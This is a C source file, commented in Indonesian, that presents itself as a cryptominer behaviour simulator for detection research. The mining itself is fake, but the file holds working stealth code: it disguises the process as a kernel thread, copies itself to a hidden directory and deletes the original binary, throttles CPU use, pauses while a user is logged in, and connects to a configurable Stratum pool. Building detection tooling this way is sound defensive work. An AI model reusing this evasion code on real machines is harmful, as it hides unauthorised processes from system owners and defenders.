/*
 * miner_sim.c - SIMULATOR cryptominer untuk riset deteksi (BUKAN malware).
 *
 * Meniru perilaku host-level miner Monero (XMRig) yang terlihat di kampanye nyata
 * (perfctl 2024, Langflow CVE-2026-33017 "procq" 2026, SANSAR "kurt" 2026):
 *   - hashing memory-hard multi-thread (scratchpad 2 MiB per thread, mirip RandomX/CN)
 *   - koneksi Stratum JSON-RPC (login/job/submit) ke pool  -> di lab hanya ke "fakepool" lokal
 *   - menyamar: nama proses palsu (prctl PR_SET_NAME + menimpa argv[0])
 *   - "fileless": menyalin diri ke direktori tersembunyi lalu menghapus binary (exe -> "(deleted)")
 *   - penghindaran: throttling CPU (duty-cycle) dan berhenti saat ada user login (seperti perfctl)
 *
 * Tidak ada kode penyebaran, eksploitasi, atau koneksi ke pool publik.
 * Opsi:
 *   -n <nama>     nama samaran (mis. "kworker/0:2", "kswapd0", "systemd-journald")
 *   -t <threads>  jumlah thread hashing
 *   -d <0..100>   duty cycle CPU (%), 100 = penuh
 *   -p host:port  alamat pool (default fakepool:3333)
 *   -L            jeda saat ada login (file /run/lab_login ada)
 *   -D <dir>      salin diri ke <dir>, exec dari sana, lalu hapus (fileless)
 *   -k            tampilkan cmdline dengan kurung siku seperti kernel thread
 *   -T <detik>    durasi hidup
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <time.h>
#include <unistd.h>

#define SCRATCH (2u * 1024u * 1024u)

static volatile int g_paused = 0;
static volatile unsigned long g_shares = 0;
static int g_duty = 100;
static int g_login_pause = 0;

static uint64_t now_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ull + ts.tv_nsec;
}

static inline uint64_t mix(uint64_t x) {
    x ^= x >> 33; x *= 0xff51afd7ed558ccdull;
    x ^= x >> 33; x *= 0xc4ceb9fe1a85ec53ull;
    x ^= x >> 33; return x;
}

static void *hash_worker(void *arg) {
    uint64_t seed = (uint64_t)(uintptr_t)arg * 0x9e3779b97f4a7c15ull;
    uint64_t *pad = malloc(SCRATCH);
    if (!pad) return NULL;
    size_t n = SCRATCH / sizeof(uint64_t);
    for (size_t i = 0; i < n; i++) pad[i] = mix(seed + i);
    uint64_t h = seed;
    const uint64_t slot = 100000000ull; /* 100 ms */
    for (;;) {
        if (g_paused) { usleep(200000); continue; }
        uint64_t start = now_ns();
        uint64_t busy = slot * (uint64_t)g_duty / 100ull;
        while (now_ns() - start < busy) {
            for (int r = 0; r < 4096; r++) {          /* akses acak memory-hard */
                size_t idx = h % n;
                h = mix(h ^ pad[idx]);
                pad[idx] = h;
            }
            if ((h & 0xFFFFF) == 0) g_shares++;          /* "share" ditemukan */
        }
        uint64_t spent = now_ns() - start;
        if (spent < slot) usleep((useconds_t)((slot - spent) / 1000ull));
    }
    return NULL;
}

static int pool_connect(const char *hostport) {
    char host[256]; const char *port = "3333";
    snprintf(host, sizeof host, "%s", hostport);
    char *c = strrchr(host, ':');
    if (c) { *c = 0; port = c + 1; }
    struct addrinfo hints = {0}, *res;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, port, &hints, &res) != 0) return -1;
    int fd = socket(res->ai_family, SOCK_STREAM, 0);
    if (fd >= 0 && connect(fd, res->ai_addr, res->ai_addrlen) != 0) { close(fd); fd = -1; }
    freeaddrinfo(res);
    return fd;
}

static void *stratum_thread(void *arg) {
    const char *pool = arg;
    char buf[4096];
    for (;;) {
        int fd = pool_connect(pool);
        if (fd < 0) { sleep(5); continue; }
        const char *login =
            "{\"id\":1,\"jsonrpc\":\"2.0\",\"method\":\"login\",\"params\":"
            "{\"login\":\"4LABWALLETxxxxxxxxxxxxxxxxxxxxxxxx\",\"pass\":\"x\","
            "\"agent\":\"XMRig/6.25.0\",\"algo\":[\"rx/0\"]}}\n";
        if (write(fd, login, strlen(login)) < 0) { close(fd); continue; }
        struct timeval tv = {1, 0};
        setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof tv);
        unsigned long sent = 0; int id = 2;
        for (;;) {
            ssize_t r = read(fd, buf, sizeof buf - 1);
            if (r == 0) break;
            if (r < 0 && errno != EAGAIN && errno != EWOULDBLOCK) break;
            while (!g_paused && sent < g_shares) {           /* kirim share */
                char msg[256];
                int len = snprintf(msg, sizeof msg,
                    "{\"id\":%d,\"jsonrpc\":\"2.0\",\"method\":\"submit\",\"params\":"
                    "{\"id\":\"lab\",\"job_id\":\"j\",\"nonce\":\"%08lx\",\"result\":\"00\"}}\n",
                    id++, sent);
                if (write(fd, msg, len) < 0) break;
                sent++;
            }
            if (g_paused) {                                   /* keepalive saja */
                const char *ka = "{\"id\":0,\"jsonrpc\":\"2.0\",\"method\":\"keepalived\"}\n";
                if (write(fd, ka, strlen(ka)) < 0) break;
                sleep(10);
            }
        }
        close(fd);
        sleep(3);
    }
    return NULL;
}

static void *login_watch(void *arg) {
    (void)arg;
    for (;;) {
        struct stat st;
        g_paused = g_login_pause && stat("/run/lab_login", &st) == 0;
        sleep(1);
    }
    return NULL;
}

int main(int argc, char **argv) {
    const char *name = "kworker/0:2", *pool = "fakepool:3333", *dir = NULL;
    int threads = 2, ttl = 300, kbr = 0, opt;
    while ((opt = getopt(argc, argv, "n:t:d:p:LD:kT:")) != -1) {
        switch (opt) {
        case 'n': name = optarg; break;
        case 't': threads = atoi(optarg); break;
        case 'd': g_duty = atoi(optarg); break;
        case 'p': pool = optarg; break;
        case 'L': g_login_pause = 1; break;
        case 'D': dir = optarg; break;
        case 'k': kbr = 1; break;
        case 'T': ttl = atoi(optarg); break;
        }
    }
    if (g_duty < 1) g_duty = 1;
    if (g_duty > 100) g_duty = 100;

    /* Tahap 1 (dropper): salin diri ke dir tersembunyi, exec ulang, hapus jejak */
    if (dir && !getenv("MSIM_STAGE2")) {
        char self[4096], dst[4096];
        ssize_t l = readlink("/proc/self/exe", self, sizeof self - 1);
        if (l > 0) {
            self[l] = 0;
            char tmp[4096];                    /* mkdir -p */
            snprintf(tmp, sizeof tmp, "%s", dir);
            for (char *q = tmp + 1; *q; q++)
                if (*q == '/') { *q = 0; mkdir(tmp, 0755); *q = '/'; }
            mkdir(tmp, 0755);
            const char *base = strrchr(name, '/') ? strrchr(name, '/') + 1 : name;
            snprintf(dst, sizeof dst, "%s/%s", dir, base);
            int in = open(self, O_RDONLY), out = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0755);
            char b[65536]; ssize_t k;
            while (in >= 0 && out >= 0 && (k = read(in, b, sizeof b)) > 0)
                if (write(out, b, k) != k) break;
            if (in >= 0) close(in);
            if (out >= 0) close(out);
            setenv("MSIM_STAGE2", dst, 1);
            execv(dst, argv);
            unsetenv("MSIM_STAGE2");          /* exec gagal (mis. mount noexec) */
            unlink(dst);
        }
    }
    const char *stage2 = getenv("MSIM_STAGE2");
    if (stage2) { unlink(stage2); unsetenv("MSIM_STAGE2"); }

    /* argumen menunjuk ke memori argv yang akan ditimpa -> salin dulu */
    static char pool_buf[256], name_buf[64];
    snprintf(pool_buf, sizeof pool_buf, "%s", pool); pool = pool_buf;
    snprintf(name_buf, sizeof name_buf, "%s", name); name = name_buf;
    /* Menyamar: comm + argv[0]; sisa argumen dihapus dari cmdline */
    prctl(PR_SET_NAME, name, 0, 0, 0);
    char *end = argv[argc - 1] + strlen(argv[argc - 1]);
    size_t space = (size_t)(end - argv[0]);
    memset(argv[0], 0, space);
    if (kbr) snprintf(argv[0], space, "[%s]", name);
    else snprintf(argv[0], space, "%s", name);

    signal(SIGPIPE, SIG_IGN);
    pthread_t t;
    pthread_create(&t, NULL, login_watch, NULL);
    pthread_create(&t, NULL, stratum_thread, (void *)pool);
    for (int i = 0; i < threads; i++)
        pthread_create(&t, NULL, hash_worker, (void *)(uintptr_t)(i + 1 + getpid()));
    sleep(ttl);
    return 0;
}
